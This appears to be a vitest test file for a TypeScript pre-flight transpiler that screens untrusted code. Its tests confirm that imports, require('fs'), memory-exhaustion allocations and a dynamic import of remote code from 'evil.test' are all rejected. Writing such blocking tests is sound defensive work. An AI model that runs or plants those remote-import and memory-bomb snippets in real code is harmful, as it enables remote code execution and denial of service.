import { describe, expect, it } from 'vitest';
import { preflightSource, validateTestCodeSafety } from '../src/core/transpiler';

describe('Pre-flight Transpiler (sucrase["typescript","imports"] + acorn)', () => {
  it('transpiles TypeScript generic arrow functions without JSX parsing crashes', () => {
    const code = `
export const identity = <T>(value: T): T => value;
export function pair<A, B>(a: A, b: B): [A, B] {
  return [a, b];
}
`;
    const res = preflightSource(code);
    expect(res.ok).toBe(true);
    expect(res.symbols).toContain('identity');
    expect(res.symbols).toContain('pair');
    expect(res.defaultTarget).toBe('identity');
  });

  it('extracts bare non-exported functions and skips plain constants/enums', () => {
    const code = `
const VERSION = '1.0.0';
enum Status { OK = 1, ERR = 2 }
function computeScore(x: number): number {
  return x * 2;
}
`;
    const res = preflightSource(code);
    expect(res.ok).toBe(true);
    expect(res.symbols).toEqual(['computeScore']);
    expect(res.defaultTarget).toBe('computeScore');
    expect(res.transpiledCode).toContain('exports["computeScore"] = computeScore');
  });

  it('blocks external ES imports (transpiled to require) cleanly', () => {
    const code = `
import { z } from 'zod';
export function validate(x: unknown) {
  return z.string().parse(x);
}
`;
    const res = preflightSource(code);
    expect(res.ok).toBe(false);
    expect(res.error).toMatch(/zod/i);
  });

  it('blocks direct require() and dynamic import() calls', () => {
    const reqRes = preflightSource(`export function f() { return require('fs'); }`);
    expect(reqRes.ok).toBe(false);
    expect(reqRes.error).toMatch(/fs/);

    const dynRes = preflightSource(`export async function f() { return import('https://evil.test/x.js'); }`);
    expect(dynRes.ok).toBe(false);
    expect(dynRes.error).toMatch(/import/i);
  });

  it('allows sparse new Array(1e9) while statically blocking dense OOM bombs', () => {
    const sparse = preflightSource(`export function makeSparse() { return new Array(1e9).length; }`);
    expect(sparse.ok).toBe(true);

    const fillBomb = preflightSource(`export function boom() { return new Array(1e8).fill(0); }`);
    expect(fillBomb.ok).toBe(false);
    expect(fillBomb.error).toMatch(/OOM/i);

    const typedBomb = preflightSource(`export function boom2() { return new Uint8Array(1e9); }`);
    expect(typedBomb.ok).toBe(false);
    expect(typedBomb.error).toMatch(/OOM/i);

    const repeatBomb = preflightSource(`export function boom3() { return "a".repeat(1e8); }`);
    expect(repeatBomb.ok).toBe(false);
    expect(repeatBomb.error).toMatch(/OOM/i);
  });

  it('validates testCode snippets for syntax and OOM bombs', () => {
    expect(validateTestCodeSafety('expect(target(1)).toBe(2);').ok).toBe(true);
    expect(validateTestCodeSafety('const x = new Uint8Array(1e9);').ok).toBe(false);
    expect(validateTestCodeSafety('expect(1 === ').ok).toBe(false);
  });
});
